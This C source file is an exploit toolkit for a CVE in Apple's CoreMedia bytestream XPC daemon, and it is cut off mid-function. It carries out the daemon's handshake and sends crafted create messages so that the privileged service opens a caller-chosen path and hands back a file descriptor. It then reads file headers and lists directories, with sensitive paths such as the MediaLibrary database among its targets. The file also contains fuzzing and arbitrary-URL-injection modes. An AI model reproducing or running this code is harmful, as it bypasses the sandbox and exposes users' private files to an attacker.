// FigXPC bytestream probe: the CoreMedia path that CVE-2026-112706 describes.
//
// The daemon is asked to open a path with its own privileges and to hand the descriptor back in the
// create reply. The sequence is the one the public reproduction uses: the memory-origin handshake
// ('.rp1', '.rp2', '.org') and then a 'Curl' message carrying 'CreationURL'. Everything goes through
// dlsym so the app does not have to link the private FigXPC helpers.

#include <dlfcn.h>
#include <fcntl.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/stat.h>
#include <CoreFoundation/CoreFoundation.h>
#include <xpc/xpc.h>
#include <dirent.h>
#include <time.h>

// One persistent connection for all probes: a connection per call exhausts mach ports and
// turns every following reply into an error.
static xpc_connection_t g_fig_connection = NULL;

static xpc_connection_t b27_fig_connection(void) {
    if (g_fig_connection) return g_fig_connection;
    typedef xpc_connection_t (*CreateMachService)(const char *name, dispatch_queue_t queue, uint64_t flags);
    CreateMachService create = (CreateMachService)dlsym(RTLD_DEFAULT, "xpc_connection_create_mach_service");
    if (!create) return NULL;
    g_fig_connection = create("com.apple.coremedia.mediaplaybackd.bytestream.xpc", NULL, 0);
    if (!g_fig_connection) return NULL;
    xpc_connection_set_event_handler(g_fig_connection, ^(xpc_object_t event) { (void)event; });
    xpc_connection_resume(g_fig_connection);
    return g_fig_connection;
}

static xpc_connection_t b27_fig_connection_reset(void) {
    if (g_fig_connection) {
        xpc_connection_cancel(g_fig_connection);
        xpc_release(g_fig_connection);
        g_fig_connection = NULL;
    }
    return b27_fig_connection();
}


static xpc_connection_t b27_fig_connection_reset(void);

// CoreMedia stays loaded for the life of the process: repeated dlopen/dlclose of a framework
// that owns dispatch machinery races with callbacks and faults.
static void *b27_coremedia(void) {
    static void *handle = NULL;
    if (!handle) {
        handle = dlopen("/System/Library/Frameworks/CoreMedia.framework/CoreMedia", RTLD_NOW);
    }
    return handle;
}

// forward declarations: the domain helper and the listing call both sit below
char *b27_figxpc_fd_probe(const char *path);
static char *b27_figxpc_fd_probe_ex(const char *path, int *keepFd);

#define B27_REPORT 8192

char g_report[B27_REPORT];
size_t g_used;

void say(const char *format, ...) {
    if (g_used >= B27_REPORT - 256) return;
    va_list args;
    va_start(args, format);
    int wrote = vsnprintf(g_report + g_used, B27_REPORT - g_used, format, args);
    va_end(args);
    if (wrote > 0) g_used += (size_t)wrote;
    if (g_used < B27_REPORT - 1) {
        g_report[g_used++] = '\n';
        g_report[g_used] = 0;
    }
}

typedef int (*FigBasicMessage)(uint32_t opcode, uint64_t value, xpc_object_t *out);
typedef int (*FigSetURL)(xpc_object_t message, const char *key, CFURLRef url);
typedef int (*FigOriginBegin)(xpc_object_t message1);
typedef int (*FigRecipientCreate)(xpc_object_t message1, xpc_object_t message2,
                                  const char *name, void **recipient);
typedef int (*FigOriginComplete)(xpc_object_t message2, void **origin);

xpc_object_t send_with_reply(xpc_connection_t connection, xpc_object_t message, const char **kind) {
    __block xpc_object_t result = NULL;
    dispatch_semaphore_t done = dispatch_semaphore_create(0);
    xpc_connection_send_message_with_reply(connection, message, dispatch_get_global_queue(0, 0),
                                           ^(xpc_object_t reply) {
        if (reply) {
            xpc_type_t type = xpc_get_type(reply);
            if (type == XPC_TYPE_DICTIONARY) {
                if (kind) *kind = "dictionary";
                xpc_retain(reply);
                result = reply;
            } else if (type == XPC_TYPE_ERROR) {
                if (kind) *kind = "error";
                xpc_retain(reply);
                result = reply;
            } else {
                if (kind) *kind = "other";
            }
        }
        dispatch_semaphore_signal(done);
    });
    dispatch_semaphore_wait(done, dispatch_time(DISPATCH_TIME_NOW, 2ull * NSEC_PER_SEC));
    return result;
}

static char *b27_figxpc_fd_probe_ex(const char *path, int *keepFd) {
    g_used = 0;
    g_report[0] = 0;

    void *coremedia = b27_coremedia();
    if (!coremedia) {
        say("no CoreMedia: %s", dlerror());
        return strdup(g_report);
    }
    FigBasicMessage basic = (FigBasicMessage)dlsym(coremedia, "FigXPCCreateBasicMessage");
    FigSetURL setURL = (FigSetURL)dlsym(coremedia, "FigXPCMessageSetCFURL");
    FigOriginBegin originBegin =
        (FigOriginBegin)dlsym(coremedia, "FigMemoryOriginBeginEstablishingMemoryRecipientByFillingInXPCMessage1");
    FigRecipientCreate recipientCreate = (FigRecipientCreate)dlsym(
        coremedia, "FigMemoryRecipientCreateWithXPCMessage1AndUpdateXPCMessage2");
    FigOriginComplete originComplete = (FigOriginComplete)dlsym(
        coremedia, "FigMemoryOriginCompleteEstablishingMemoryRecipientUsingXPCMessage2");
    if (!basic || !setURL || !originBegin || !recipientCreate || !originComplete) {
        say("missing symbol basic=%p url=%p begin=%p recip=%p complete=%p",
            (void *)basic, (void *)setURL, (void *)originBegin, (void *)recipientCreate,
            (void *)originComplete);
        return strdup(g_report);
    }

    // the SDK marks the mach-service constructor unavailable on iOS; the symbol is there at runtime
    typedef xpc_connection_t (*CreateMachService)(const char *name, dispatch_queue_t queue, uint64_t flags);
    CreateMachService createMachService =
        (CreateMachService)dlsym(RTLD_DEFAULT, "xpc_connection_create_mach_service");
    if (!createMachService) {
        say("no xpc_connection_create_mach_service");
        return strdup(g_report);
    }
    xpc_connection_t connection = createMachService(
        "com.apple.coremedia.mediaplaybackd.bytestream.xpc", NULL, 0);
    if (!connection) {
        say("no connection");
        return strdup(g_report);
    }
    xpc_connection_set_event_handler(connection, ^(xpc_object_t event) { (void)event; });
    xpc_connection_resume(connection);
    say("connected");

    // '.rp1' -> message 2 -> '.rp2'
    xpc_object_t message1 = NULL;
    if (basic(0x2e727031, 0, &message1) == 0 && message1) {
        const char *kind = "?";
        xpc_object_t reply1 = send_with_reply(connection, message1, &kind);
        say(".rp1 reply=%s", kind);
        if (reply1) {
            xpc_object_t message2 = NULL;
            if (xpc_get_type(reply1) == XPC_TYPE_DICTIONARY && basic(0x2e727032, 0, &message2) == 0 && message2) {
                void *recipient = NULL;
                int status = recipientCreate(reply1, message2, "mconf", &recipient);
                const char *kind2 = "?";
                xpc_object_t reply2 = send_with_reply(connection, message2, &kind2);
                say(".rp2 status=%d reply=%s recipient=%d", status, kind2, recipient != NULL);
                if (reply2) xpc_release(reply2);
                xpc_release(message2);
            }
            xpc_release(reply1);
        }
        xpc_release(message1);
    }

    // '.org'
    xpc_object_t org = NULL;
    if (basic(0x2e6f7267, 0, &org) == 0 && org) {
        int began = originBegin(org);
        const char *kind = "?";
        xpc_object_t reply = send_with_reply(connection, org, &kind);
        say(".org begin=%d reply=%s", began, kind);
        if (reply) {
            if (xpc_get_type(reply) == XPC_TYPE_DICTIONARY) {
                void *origin = NULL;
                int done = originComplete(reply, &origin);
                say(".org complete=%d origin=%d", done, origin != NULL);
            }
            xpc_release(reply);
        }
        xpc_release(org);
    }

    // 'Curl' with CreationURL
    xpc_object_t curl = NULL;
    if (basic(0x4375726c, 0, &curl) != 0 || !curl) {
        say("no Curl message");
        return strdup(g_report);
    }
    CFURLRef url = CFURLCreateFromFileSystemRepresentation(NULL, (const UInt8 *)path, (CFIndex)strlen(path),
                                                           false);
    int setResult = setURL(curl, "CreationURL", url);
    xpc_dictionary_set_uint64(curl, "FileOpenOptions", 0);
    say("Curl setURL=%d path=%s", setResult, path);
    if (url) CFRelease(url);

    const char *kind = "?";
    xpc_object_t reply = send_with_reply(connection, curl, &kind);
    say("Curl reply=%s", kind);
    xpc_release(curl);

    if (reply && xpc_get_type(reply) == XPC_TYPE_DICTIONARY) {
        xpc_object_t details = xpc_dictionary_get_value(reply, "ByteStreamDetails");
        if (!details) {
            int64_t error = xpc_dictionary_get_int64(reply, ".ErrorReturn");
            char *text = xpc_copy_description(reply);
            say("DENIED error=%lld desc=%.300s", (long long)error, text ? text : "");
            if (text) free(text);
        } else {
            uint64_t objectID = xpc_dictionary_get_uint64(details, "ObjectID");
            uint64_t length = xpc_dictionary_get_uint64(details, "EntireLength");
            uint64_t serverPID = xpc_dictionary_get_uint64(details, "ServerPID");
            say("STREAM oid=%llu len=%llu serverpid=%llu", (unsigned long long)objectID,
                (unsigned long long)length, (unsigned long long)serverPID);
            int fd = xpc_dictionary_dup_fd(details, "FileDescriptor");
            if (fd >= 0) {
                struct stat info;
                if (fstat(fd, &info) == 0) {
                    say("FD fd=%d size=%lld mode=%o uid=%d", fd, (long long)info.st_size,
                        (unsigned)(info.st_mode & 07777), (int)info.st_uid);
                } else {
                    say("FD fd=%d fstat failed", fd);
                }
                unsigned char head[64];
                ssize_t got = pread(fd, head, sizeof(head), 0);
                if (got > 0) {
                    char hex[160];
                    size_t at = 0;
                    for (ssize_t i = 0; i < got && at + 3 < sizeof(hex); i++) {
                        at += (size_t)snprintf(hex + at, sizeof(hex) - at, "%02x", head[i]);
                    }
                    say("HEAD %s", hex);
                }
                if (keepFd) {
                    *keepFd = fd;
                } else {
                    close(fd);
                }
            } else {
                say("no FileDescriptor in ByteStreamDetails");
            }
        }
    }
    if (reply) xpc_release(reply);
    xpc_connection_cancel(connection);
    xpc_release(connection);
    return strdup(g_report);
}

// The same create path as b27_figxpc_fd_probe, but the report is a single line: OPEN with the
// descriptor's metadata, or DENIED with the daemon's code. No content is read.
char *b27_figxpc_domain_probe(const char *path) {
    static char line[512];
    char *full = b27_figxpc_fd_probe(path);
    if (!full) {
        snprintf(line, sizeof(line), "NOANSWER · %s", path);
        return line;
    }
    // take the last meaningful line: FD/DENIED/no FileDescriptor
    char *result = "NOANSWER";
    const char *cursor = full;
    char buffer[512];
    while (*cursor) {
        const char *end = strchr(cursor, '\n');
        size_t length = end ? (size_t)(end - cursor) : strlen(cursor);
        if (length < sizeof(buffer)) {
            memcpy(buffer, cursor, length);
            buffer[length] = 0;
            if (strncmp(buffer, "FD ", 3) == 0) {
                snprintf(line, sizeof(line), "OPEN %s", buffer + 3);
                result = line;
                break;
            }
            if (strncmp(buffer, "DENIED", 6) == 0) {
                snprintf(line, sizeof(line), "REFUSED %.120s", buffer);
                result = line;
            }
            if (strncmp(buffer, "no FileDescriptor", 17) == 0) {
                snprintf(line, sizeof(line), "OPEN but no descriptor");
                result = line;
            }
        }
        if (!end) break;
        cursor = end + 1;
    }
    free(full);
    return (char *)result;
}

/// The descriptor is closed before returning; the report is the whole transcript.
char *b27_figxpc_fd_probe(const char *path) {
    return b27_figxpc_fd_probe_ex(path, NULL);
}

/// Opens `path` through the bytestream service and, when the descriptor is a directory, lists its entries
/// into `out`. Names only: no file content is read. Returns the entry count, or a negative code.
int b27_figxpc_list(const char *path, char *out, size_t capacity) {
    if (!out || capacity < 64) return -1;
    out[0] = 0;
    int kept = -1;
    char *report = b27_figxpc_fd_probe_ex(path, &kept);
    if (report) {
        const char *denied = strstr(report, "DENIED");
        if (denied) {
            snprintf(out, capacity, "REFUSED %.80s", denied);
            free(report);
            if (kept >= 0) close(kept);
            return -3;
        }
        free(report);
    }
    if (kept < 0) {
        snprintf(out, capacity, "NO DESCRIPTOR");
        return -4;
    }
    DIR *directory = fdopendir(kept);
    if (!directory) {
        snprintf(out, capacity, "NOT A DIRECTORY");
        close(kept);
        return -5;
    }
    size_t used = 0;
    int count = 0;
    struct dirent *entry;
    while ((entry = readdir(directory)) != NULL && count < 200) {
        const char *name = entry->d_name;
        size_t length = strlen(name);
        if (used + length + 2 >= capacity) break;
        memcpy(out + used, name, length);
        used += length;
        out[used++] = ' ';
        count++;
    }
    out[used] = 0;
    closedir(directory);
    return count;
}


// ---------------------------------------------------------------------------
// Structural mutation mode: the handshake values, the file-open options and an
// extra dictionary key are caller-controlled, so the daemon's parsing of the
// create message can be probed field by field.
// ---------------------------------------------------------------------------

char *b27_figxpc_fuzz(const char *path, uint64_t options, uint64_t hs1, uint64_t hs2, uint64_t hs3,
                      const uint8_t *extra, int extraLen, int extraAsData) {
    g_used = 0;
    g_report[0] = 0;

    void *coremedia = b27_coremedia();
    if (!coremedia) {
        say("no CoreMedia: %s", dlerror());
        return strdup(g_report);
    }
    FigBasicMessage basic = (FigBasicMessage)dlsym(coremedia, "FigXPCCreateBasicMessage");
    FigSetURL setURL = (FigSetURL)dlsym(coremedia, "FigXPCMessageSetCFURL");
    FigOriginBegin originBegin =
        (FigOriginBegin)dlsym(coremedia, "FigMemoryOriginBeginEstablishingMemoryRecipientByFillingInXPCMessage1");
    FigRecipientCreate recipientCreate = (FigRecipientCreate)dlsym(
        coremedia, "FigMemoryRecipientCreateWithXPCMessage1AndUpdateXPCMessage2");
    FigOriginComplete originComplete = (FigOriginComplete)dlsym(
        coremedia, "FigMemoryOriginCompleteEstablishingMemoryRecipientUsingXPCMessage2");
    if (!basic || !setURL || !originBegin || !recipientCreate || !originComplete) {
        say("missing symbol");
        return strdup(g_report);
    }

    typedef xpc_connection_t (*CreateMachService)(const char *name, dispatch_queue_t queue, uint64_t flags);
    CreateMachService createMachService =
        (CreateMachService)dlsym(RTLD_DEFAULT, "xpc_connection_create_mach_service");
    if (!createMachService) {
        say("no xpc_connection_create_mach_service");
        return strdup(g_report);
    }
    xpc_connection_t connection = createMachService(
        "com.apple.coremedia.mediaplaybackd.bytestream.xpc", NULL, 0);
    if (!connection) {
        say("no connection");
        return strdup(g_report);
    }
    xpc_connection_set_event_handler(connection, ^(xpc_object_t event) { (void)event; });
    xpc_connection_resume(connection);

    xpc_object_t message1 = NULL;
    if (basic(0x2e727031, hs1, &message1) == 0 && message1) {
        const char *kind = "?";
        xpc_object_t reply1 = send_with_reply(connection, message1, &kind);
        say(".rp1 value=%llu reply=%s", (unsigned long long)hs1, kind);
        if (reply1) {
            xpc_object_t message2 = NULL;
            if (xpc_get_type(reply1) == XPC_TYPE_DICTIONARY && basic(0x2e727032, hs2, &message2) == 0 && message2) {
                void *recipient = NULL;
                int status = recipientCreate(reply1, message2, "mconf", &recipient);
                const char *kind2 = "?";
                xpc_object_t reply2 = send_with_reply(connection, message2, &kind2);
                say(".rp2 value=%llu status=%d reply=%s recipient=%d",
                    (unsigned long long)hs2, status, kind2, recipient != NULL);
                if (reply2) xpc_release(reply2);
                xpc_release(message2);
            }
            xpc_release(reply1);
        }
        xpc_release(message1);
    }

    xpc_object_t org = NULL;
    if (basic(0x2e6f7267, hs3, &org) == 0 && org) {
        int began = originBegin(org);
        const char *kind = "?";
        xpc_object_t reply = send_with_reply(connection, org, &kind);
        say(".org value=%llu begin=%d reply=%s", (unsigned long long)hs3, began, kind);
        if (reply) {
            if (xpc_get_type(reply) == XPC_TYPE_DICTIONARY) {
                void *origin = NULL;
                int done = originComplete(reply, &origin);
                say(".org complete=%d origin=%d", done, origin != NULL);
            }
            xpc_release(reply);
        }
        xpc_release(org);
    }

    xpc_object_t curl = NULL;
    if (basic(0x4375726c, 0, &curl) != 0 || !curl) {
        say("no Curl message");
        xpc_connection_cancel(connection);
        xpc_release(connection);
            return strdup(g_report);
    }
    CFURLRef url = CFURLCreateFromFileSystemRepresentation(NULL, (const UInt8 *)path, (CFIndex)strlen(path), false);
    int setResult = setURL(curl, "CreationURL", url);
    xpc_dictionary_set_uint64(curl, "FileOpenOptions", options);
    if (url) CFRelease(url);
    if (extraLen > 0 && extra) {
        if (extraAsData) {
            xpc_dictionary_set_data(curl, "B27X", extra, (size_t)extraLen);
        } else {
            char *terminated = (char *)malloc((size_t)extraLen + 1);
            if (terminated) {
                memcpy(terminated, extra, (size_t)extraLen);
                terminated[extraLen] = 0;
                xpc_dictionary_set_string(curl, "B27X", terminated);
                free(terminated);
            }
        }
    }
    say("Curl setURL=%d options=%llu extras=%d", setResult, (unsigned long long)options, extraLen);

    const char *kind = "?";
    xpc_object_t reply = send_with_reply(connection, curl, &kind);
    say("Curl reply=%s", kind);
    xpc_release(curl);

    if (reply) {
        if (xpc_get_type(reply) == XPC_TYPE_DICTIONARY) {
            xpc_object_t details = xpc_dictionary_get_value(reply, "ByteStreamDetails");
            if (details) {
                say("STREAM ok");
            } else {
                int64_t error = xpc_dictionary_get_int64(reply, ".ErrorReturn");
                say("DENIED error=%lld", (long long)error);
            }
        }
        xpc_release(reply);
    }
    xpc_connection_cancel(connection);
    xpc_release(connection);
    return strdup(g_report);
}


// ---------------------------------------------------------------------------

// Campaign mode: the handshake is done once, then only the Curl message is mutated, so the
// daemon's parser sees many different create messages over one connection.
static uint64_t b27_rng(uint64_t *state) {
    uint64_t x = *state;
    x ^= x << 13;
    x ^= x >> 7;
    x ^= x << 17;
    *state = x;
    return x;
}

static const char *b27_campaign_paths[] = {
    "/etc/hosts",
    "/private/var/mobile/Media/iTunes_Control/iTunes/MediaLibrary.sqlitedb",
    "/private/var/mobile/Media/iTunes_Control/iTunes",
    "/System/Library/CoreServices/SystemVersion.plist",
    "/"
};

char *b27_figxpc_campaign(int iterations, uint64_t seed) {
    g_used = 0;
    g_report[0] = 0;

    void *coremedia = b27_coremedia();
    if (!coremedia) { say("no CoreMedia"); return strdup(g_report); }
    FigBasicMessage basic = (FigBasicMessage)dlsym(coremedia, "FigXPCCreateBasicMessage");
    FigSetURL setURL = (FigSetURL)dlsym(coremedia, "FigXPCMessageSetCFURL");
    FigOriginBegin originBegin = (FigOriginBegin)dlsym(
        coremedia, "FigMemoryOriginBeginEstablishingMemoryRecipientByFillingInXPCMessage1");
    FigRecipientCreate recipientCreate = (FigRecipientCreate)dlsym(
        coremedia, "FigMemoryRecipientCreateWithXPCMessage1AndUpdateXPCMessage2");
    FigOriginComplete originComplete = (FigOriginComplete)dlsym(
        coremedia, "FigMemoryOriginCompleteEstablishingMemoryRecipientUsingXPCMessage2");
    if (!basic || !setURL || !originBegin || !recipientCreate || !originComplete) {
        say("missing symbol");
        return strdup(g_report);
    }

    xpc_connection_t connection = b27_fig_connection_reset();
    if (!connection) { say("no connection"); return strdup(g_report); }

    // handshake once, with one retry on a fresh connection
    const char *kind1 = "?";
    xpc_object_t reply1 = NULL;
    for (int attempt = 0; attempt < 2; attempt++) {
        xpc_object_t message1 = NULL;
        if (basic(0x2e727031, 0, &message1) != 0 || !message1) { say("no rp1"); break; }
        reply1 = send_with_reply(connection, message1, &kind1);
        xpc_release(message1);
        if (reply1 && xpc_get_type(reply1) == XPC_TYPE_DICTIONARY) break;
        if (reply1) { xpc_release(reply1); reply1 = NULL; }
        connection = b27_fig_connection_reset();
        if (!connection) break;
    }
    if (!reply1 || xpc_get_type(reply1) != XPC_TYPE_DICTIONARY) {
        say("handshake rp1 failed: %s", kind1);
        if (reply1) xpc_release(reply1);
        return strdup(g_report);
    }
    xpc_object_t message2 = NULL;
    basic(0x2e727032, 0, &message2);
    if (message2) {
        void *recipient = NULL;
        recipientCreate(reply1, message2, "mconf", &recipient);
        const char *kind2 = "?";
        xpc_object_t reply2 = send_with_reply(connection, message2, &kind2);
        if (reply2) xpc_release(reply2);
        xpc_release(message2);
    }
    xpc_release(reply1);

    xpc_object_t org = NULL;
    if (basic(0x2e6f7267, 0, &org) == 0 && org) {
        originBegin(org);
        const char *kind3 = "?";
        xpc_object_t reply3 = send_with_reply(connection, org, &kind3);
        if (reply3) {
            if (xpc_get_type(reply3) == XPC_TYPE_DICTIONARY) {
                void *origin = NULL;
                originComplete(reply3, &origin);
            }
            xpc_release(reply3);
        }
        xpc_release(org);
    }

    uint64_t state = seed ? seed : 0x9e3779b97f4a7c15ull;
    struct timespec started;
    clock_gettime(CLOCK_MONOTONIC, &started);

    int completed = 0, streams = 0, denied = 0, errors = 0, others = 0, errorsInRow = 0;
    int recorded = 0;

    for (int i = 0; i < iterations; i++) {
        struct timespec now;
        clock_gettime(CLOCK_MONOTONIC, &now);
        if (now.tv_sec - started.tv_sec > 10) { say("TIME BUDGET at i=%d", i); break; }
        completed = i + 1;

        uint64_t options = b27_rng(&state) & 0x00000000FFFFFFFFull;
        int pathIndex = (int)(b27_rng(&state) % 5);
        int extraLen = (int)(b27_rng(&state) % 5) * 64;
        int asData = (int)(b27_rng(&state) & 1);
        const char *path = b27_campaign_paths[pathIndex];

        xpc_object_t curl = NULL;
        if (basic(0x4375726c, 0, &curl) != 0 || !curl) continue;
        CFURLRef url = CFURLCreateFromFileSystemRepresentation(NULL, (const UInt8 *)path,
                                                               (CFIndex)strlen(path), false);
        setURL(curl, "CreationURL", url);
        if (url) CFRelease(url);
        xpc_dictionary_set_uint64(curl, "FileOpenOptions", options);
        if (extraLen > 0) {
            char extra[257];
            for (int j = 0; j < extraLen; j++) extra[j] = (char)(b27_rng(&state) & 0xFF);
            extra[extraLen] = 0;
            if (asData) {
                xpc_dictionary_set_data(curl, "B27X", extra, (size_t)extraLen);
            } else {
                xpc_dictionary_set_string(curl, "B27X", extra);
            }
        }
        const char *kind4 = "?";
        xpc_object_t reply4 = send_with_reply(connection, curl, &kind4);
        xpc_release(curl);

        if (!reply4) {
            others++;
            errorsInRow++;
        } else if (xpc_get_type(reply4) == XPC_TYPE_ERROR) {
            errors++;
            errorsInRow++;
            if (recorded < 4) {
                say("ERROR i=%d path=%s options=%llu extra=%d data=%d",
                    i, path, (unsigned long long)options, extraLen, asData);
                recorded++;
            }
            xpc_release(reply4);
            if (errorsInRow >= 6) { say("ABORT errors in row at i=%d", i); break; }
            connection = b27_fig_connection_reset();
            if (!connection) break;
            continue;
        } else {
            errorsInRow = 0;
            if (xpc_dictionary_get_value(reply4, "ByteStreamDetails")) {
                streams++;
            } else {
                denied++;
            }
            xpc_release(reply4);
        }
    }

    say("SUMMARY iterations=%d completed=%d streams=%d denied=%d errors=%d other=%d",
        iterations, completed, streams, denied, errors, others);
    return strdup(g_report);
}


// ---------------------------------------------------------------------------
// CreationURL wire format: how a CFURL looks inside the XPC create message.
// ---------------------------------------------------------------------------

static void *b27_corefoundation(void) {
    static void *handle = NULL;
    if (!handle) {
        handle = dlopen("/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation", RTLD_NOW);
    }
    return handle;
}

char *b27_cfurl_wire(const char *path) {
    void *cf = b27_corefoundation();
    if (!cf) return strdup("no CoreFoundation");
    typedef CFURLRef (*CreateURL)(CFAllocatorRef, const UInt8 *, CFIndex, Boolean);
    typedef xpc_object_t (*CreateXPC)(CFTypeRef);
    CreateURL makeURL = (CreateURL)dlsym(cf, "CFURLCreateFromFileSystemRepresentation");
    CreateXPC makeXPC = (CreateXPC)dlsym(cf, "_CFXPCCreateXPCObjectFromCFObject");
    if (!makeURL || !makeXPC) {
        char buffer[256];
        snprintf(buffer, sizeof buffer, "missing symbol url=%p xpc=%p", (void *)makeURL, (void *)makeXPC);
        return strdup(buffer);
    }
    CFURLRef url = makeURL(NULL, (const UInt8 *)path, (CFIndex)strlen(path), false);
    if (!url) return strdup("no CFURL");
    xpc_object_t wire = makeXPC(url);
    CFRelease(url);
    if (!wire) return strdup("no xpc object");
    char *description = xpc_copy_description(wire);
    xpc_release(wire);
    return description ? description : strdup("no description");
}

static xpc_object_t b27_copy_except(xpc_object_t source, const char *skipKey) {
    xpc_object_t copy = xpc_dictionary_create(NULL, NULL, 0);
    xpc_dictionary_apply(source, ^bool (const char *key, xpc_object_t value) {
        if (skipKey && strcmp(key, skipKey) == 0) return true;
        xpc_dictionary_set_value(copy, key, value);
        return true;
    });
    return copy;
}

// mode: 0 = control through FigXPCMessageSetCFURL, 1 = wire object verbatim,
// 2 = empty dictionary, 3 = wire object without "$class", 4 = plain string,
// 5 = no CreationURL key at all.
char *b27_figxpc_raw(const char *path, int mode) {
    g_used = 0;
    g_report[0] = 0;

    xpc_connection_t connection = NULL;
    xpc_object_t message1 = NULL, reply1 = NULL, message2 = NULL, org = NULL, curl = NULL, reply4 = NULL;
    CFURLRef url = NULL;

    void *coremedia = b27_coremedia();
    void *cf = b27_corefoundation();
    if (!coremedia || !cf) { say("no frameworks"); goto cleanup; }
    FigBasicMessage basic = (FigBasicMessage)dlsym(coremedia, "FigXPCCreateBasicMessage");
    FigSetURL setURL = (FigSetURL)dlsym(coremedia, "FigXPCMessageSetCFURL");
    FigOriginBegin originBegin = (FigOriginBegin)dlsym(
        coremedia, "FigMemoryOriginBeginEstablishingMemoryRecipientByFillingInXPCMessage1");
    FigRecipientCreate recipientCreate = (FigRecipientCreate)dlsym(
        coremedia, "FigMemoryRecipientCreateWithXPCMessage1AndUpdateXPCMessage2");
    FigOriginComplete originComplete = (FigOriginComplete)dlsym(
        coremedia, "FigMemoryOriginCompleteEstablishingMemoryRecipientUsingXPCMessage2");
    typedef CFURLRef (*CreateURL)(CFAllocatorRef, const UInt8 *, CFIndex, Boolean);
    typedef xpc_object_t (*CreateXPC)(CFTypeRef);
    CreateURL makeURL = (CreateURL)dlsym(cf, "CFURLCreateFromFileSystemRepresentation");
    CreateXPC makeXPC = (CreateXPC)dlsym(cf, "_CFXPCCreateXPCObjectFromCFObject");
    if (!basic || !originBegin || !recipientCreate || !originComplete || !makeURL || !makeXPC) {
        say("missing symbol");
        goto cleanup;
    }

    typedef xpc_connection_t (*B27CreateMachService)(const char *name, dispatch_queue_t queue, uint64_t flags);
    B27CreateMachService b27create = (B27CreateMachService)dlsym(RTLD_DEFAULT, "xpc_connection_create_mach_service");
    if (!b27create) { say("no create"); goto cleanup; }
    connection = b27create("com.apple.coremedia.mediaplaybackd.bytestream.xpc", NULL, 0);
    if (!connection) { say("no connection"); goto cleanup; }
    xpc_connection_set_event_handler(connection, ^(xpc_object_t event) { (void)event; });
    xpc_connection_resume(connection);
    say("connected");

    if (basic(0x2e727031, 0, &message1) != 0 || !message1) { say("no rp1"); goto cleanup; }
    const char *kind1 = "?";
    reply1 = send_with_reply(connection, message1, &kind1);
    if (!reply1 || xpc_get_type(reply1) != XPC_TYPE_DICTIONARY) {
        say("handshake failed %s", kind1);
        goto cleanup;
    }
    if (basic(0x2e727032, 0, &message2) == 0 && message2) {
        void *recipient = NULL;
        recipientCreate(reply1, message2, "mconf", &recipient);
        const char *kind2 = "?";
        xpc_object_t reply2 = send_with_reply(connection, message2, &kind2);
        if (reply2) xpc_release(reply2);
    }
    if (basic(0x2e6f7267, 0, &org) == 0 && org) {
        originBegin(org);
        const char *kind3 = "?";
        xpc_object_t reply3 = send_with_reply(connection, org, &kind3);
        if (reply3) {
            if (xpc_get_type(reply3) == XPC_TYPE_DICTIONARY) {
                void *origin = NULL;
                originComplete(reply3, &origin);
            }
            xpc_release(reply3);
        }
    }
    if (basic(0x4375726c, 0, &curl) != 0 || !curl) { say("no Curl"); goto cleanup; }

    url = makeURL(NULL, (const UInt8 *)path, (CFIndex)strlen(path), false);
    if (mode == 0) {
        int status = setURL ? setURL(curl, "CreationURL", url) : -1;
        say("mode=0 setURL=%d", status);
    } else if (mode == 1 || mode == 3) {
        xpc_object_t wire = url ? makeXPC(url) : NULL;
        if (wire) {
            xpc_object_t value = (mode == 3) ? b27_copy_except(wire, "com.apple.CFURL.magic") : wire;
            xpc_dictionary_set_value(curl, "CreationURL", value);
            if (mode == 3) xpc_release(value);
            xpc_release(wire);
            say("mode=%d wire set", mode);
        } else {
            say("mode=%d no wire", mode);
        }
    } else if (mode == 2) {
        xpc_object_t empty = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_value(curl, "CreationURL", empty);
        xpc_release(empty);
        say("mode=2 empty dictionary");
    } else if (mode == 4) {
        xpc_dictionary_set_string(curl, "CreationURL", path);
        say("mode=4 string");
    } else {
        say("mode=5 no CreationURL");
    }
    xpc_dictionary_set_uint64(curl, "FileOpenOptions", 0);

    const char *kind4 = "?";
    reply4 = send_with_reply(connection, curl, &kind4);
    say("Curl reply=%s", kind4);
    if (reply4) {
        if (xpc_get_type(reply4) == XPC_TYPE_DICTIONARY) {
            int64_t error = xpc_dictionary_get_int64(reply4, ".ErrorReturn");
            say("reply dictionary error=%lld details=%d", (long long)error,
                xpc_dictionary_get_value(reply4, "ByteStreamDetails") != NULL);
        }
    } else {
        say("NO REPLY");
    }

cleanup:
    if (url) CFRelease(url);
    if (reply4) xpc_release(reply4);
    if (curl) xpc_release(curl);
    if (org) xpc_release(org);
    if (message2) xpc_release(message2);
    if (reply1) xpc_release(reply1);
    if (message1) xpc_release(message1);
    if (connection) { xpc_connection_cancel(connection); xpc_release(connection); }
    return strdup(g_report);
}


// ---------------------------------------------------------------------------
// Arbitrary CFURL injection: the string and the base chain are caller-controlled,
// so the daemon's own CFURL parser sees the URLs we choose.
// ---------------------------------------------------------------------------

static xpc_object_t b27_url_dict_from_template(xpc_object_t templateWire, const char *string) {
    xpc_object_t value = xpc_dictionary_create(NULL, NULL, 0);
    xpc_object_t magic = xpc_dictionary_get_value(templateWire, "com.apple.CFURL.magic");
    if (magic) xpc_dictionary_set_value(value, "com.apple.CFURL.magic", magic);
    xpc_dictionary_set_value(value, "com.apple.CFURL.base", xpc_null_create());
    if (string) xpc_dictionary_set_string(value, "com.apple.CFURL.string", string);
    return value;
}

char *b27_figxpc_url_custom(const char *templatePath, const char *string, int depth) {
    g_used = 0;
    g_report[0] = 0;

    xpc_connection_t connection = NULL;
    xpc_object_t message1 = NULL, reply1 = NULL, message2 = NULL, org = NULL, curl = NULL, reply4 = NULL;
    xpc_object_t crafted = NULL;
    CFURLRef url = NULL;

    void *coremedia = b27_coremedia();
    void *cf = b27_corefoundation();
    if (!coremedia || !cf) { say("no frameworks"); goto cleanup; }
    FigBasicMessage basic = (FigBasicMessage)dlsym(coremedia, "FigXPCCreateBasicMessage");
    FigOriginBegin originBegin = (FigOriginBegin)dlsym(
        coremedia, "FigMemoryOriginBeginEstablishingMemoryRecipientByFillingInXPCMessage1");
    FigRecipientCreate recipientCreate = (FigRecipientCreate)dlsym(
        coremedia, "FigMemoryRecipientCreateWithXPCMessage1AndUpdateXPCMessage2");
    FigOriginComplete originComplete = (FigOriginComplete)dlsym(
        coremedia, "FigMemoryOriginCompleteEstablishingMemoryRecipientUsingXPCMessage2");
    typedef CFURLRef (*CreateURL)(CFAllocatorRef, const UInt8 *, CFIndex, Boolean);
